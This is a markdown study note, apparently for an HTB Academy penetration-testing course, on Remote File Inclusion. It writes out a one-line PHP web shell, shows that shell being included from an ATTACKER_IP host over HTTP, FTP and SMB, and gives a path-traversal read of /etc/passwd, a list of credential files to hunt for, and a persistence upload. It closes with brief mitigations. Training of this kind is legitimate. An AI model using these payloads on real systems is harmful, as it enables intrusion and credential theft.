```markdown
---
tags:
  - cpts
  - penetration-testing
  - remote-file-inclusion
date: "2023-10-05"
status: complete
difficulty: intermediate
---

# Remote File Inclusion (RFI) - HTB Academy Guide

> **🎯 Objective:** Understand and exploit Remote File Inclusion vulnerabilities to execute arbitrary code on a target server.

---

## 📋 Overview

Remote File Inclusion (RFI) allows attackers to include and execute files from external servers. Unlike Local File Inclusion (LFI), RFI enables direct remote code execution by hosting malicious files on attacker-controlled servers.

**Key Difference from LFI:**
- **LFI:** Includes local files from the target server
- **RFI:** Includes remote files from external servers controlled by the attacker

**Impact:**
- **Direct Remote Code Execution** - Execute arbitrary code via remote scripts
- **Web Shell Deployment** - Persistent access through uploaded shells  
- **Server-Side Request Forgery (SSRF)** - Internal network reconnaissance
- **Lateral Movement** - Access internal services and systems

---

## 🔍 Phase 1: Discovery & Enumeration

### Initial Reconnaissance
```bash
nmap -sV TARGET_IP
```

### Service-Specific Enumeration
```bash
curl http://TARGET_IP/phpinfo.php
curl http://TARGET_IP/index.php?page=../../../../etc/passwd
```

### High-Value Targets to Search For

| File/Artifact | Why It Matters |
|---|---|
| `creds.txt` / `credentials.xml` | Plaintext credentials |
| `backup.zip` / `*.bak` / `*.old` | Forgotten sensitive data |
| `KeePass (*.kdbx)` | Password database |
| `web.config` / `config.php` | DB connection strings |
| `groups.xml` / `services.xml` | GPP Password (cpassword) |
| `id_rsa` / `id_ed25519` | SSH private keys |
| `database.yml` / `.env` | Framework DB configs |
| `*.vpn` / `*.ovpn` | VPN profiles |
| `unattend.xml` / `sysprep.inf` | Windows unattend creds |
| `NTDS.dit` / `SAM` / `SYSTEM` | Domain hash extraction |

> [!TIP] Keyword Search Strategy
> Always grep for these keywords in downloaded files:
> ```text
> password | passwd | pwd | secret | token | key | credential
> conn | connect | auth | login | admin | root | backup
> ```

---

## 💥 Phase 2: Vulnerability Identification

### Common Findings Matrix

| Finding | Impact | Severity |
|---|---|---|
| PHP `allow_url_include` enabled | Full RCE via RFI | Critical |
| Insecure file inclusion functions (e.g., `include()`) | Remote code execution possible | High |
| Unrestricted FTP access | Potential for RFI using FTP protocol | Medium |

### Misconfiguration Checklist
- [ ] PHP configuration allows URL includes (`allow_url_include = On`)
- [ ] File inclusion functions are misconfigured to accept remote URLs
- [ ] Insecure FTP server configurations

---

## ⚔️ Phase 3: Exploitation

### Attack Vector 1: HTTP Protocol RFI
```bash
# Step 1: Create Malicious PHP File
echo '<?php system($_GET["cmd"]); ?>' > shell.php

# Step 2: Host on Attacker Server
sudo python3 -m http.server 80

# Step 3: Execute RFI Attack
http://TARGET_IP/index.php?page=http://ATTACKER_IP/shell.php&cmd=id
```

### Attack Vector 2: FTP Protocol RFI
```bash
# Install and Configure FTP Server
pip3 install pyftpdlib
sudo python3 -m pyftpdlib -p 21 -d /path/to/files -w

# Execute RFI via FTP
http://TARGET_IP/index.php?page=ftp://ATTACKER_IP/shell.php&cmd=id
```

### Attack Vector 3: SMB Protocol RFI (Windows)
```bash
# Install Impacket and Start SMB Server
pip3 install impacket
sudo impacket-smbserver -smb2support share $(pwd)

# Execute RFI via SMB
http://TARGET_IP/index.php?page=\\ATTACKER_IP\share\shell.php&cmd=id
```

---

## 🧠 Phase 4: Post-Exploitation

### Privilege Escalation Paths
```bash
# Enumerate and find flags
http://TARGET_IP/index.php?language=http://ATTACKER_IP/shell.php&cmd=find / -name "*flag*" 2>/dev/null
```

### Persistence & Lateral Movement
```bash
# Upload persistent web shell
curl -T malicious.png http://TARGET_IP/upload/
```

---

## 🗺️ Exam Mental Model

```text
RFI -> HTTP/FTP/SMB Protocol RFI -> Remote Code Execution (RCE) -> Internal Reconnaissance -> Persistent Access
```

> [!SUCCESS] RFI Rule of Thumb
> Always check PHP configuration and file inclusion functions for remote URL capabilities.

---

## 🛡️ Defensive Perspective

| Attack | Detection | Mitigation |
|---|---|---|
| HTTP/FTP/SMB Protocol RFI | Monitor network traffic for unusual external requests to include files | Disable `allow_url_include` in PHP, restrict FTP and SMB access |

---

## 📚 Key Takeaways

> [!ABSTRACT] Must Remember
> 1. **PHP Configuration:** Ensure `allow_url_include = Off`.
> 2. **File Inclusion Functions:** Restrict functions to only include local files.
> 3. **Network Security:** Secure FTP and SMB protocols from external access.

---

## 🔗 Related Topics

- [[LFI - Local File Inclusion]]
- [[SSRF - Server-Side Request Forgery]]
- [[Web Shell Deployment]]

---

## 🧪 Practice

- [ ] HTB Room: RFI Lab
- [ ] CTF Challenge: Remote Code Execution via RFI
- [ ] Reproduce exploit manually without tools
```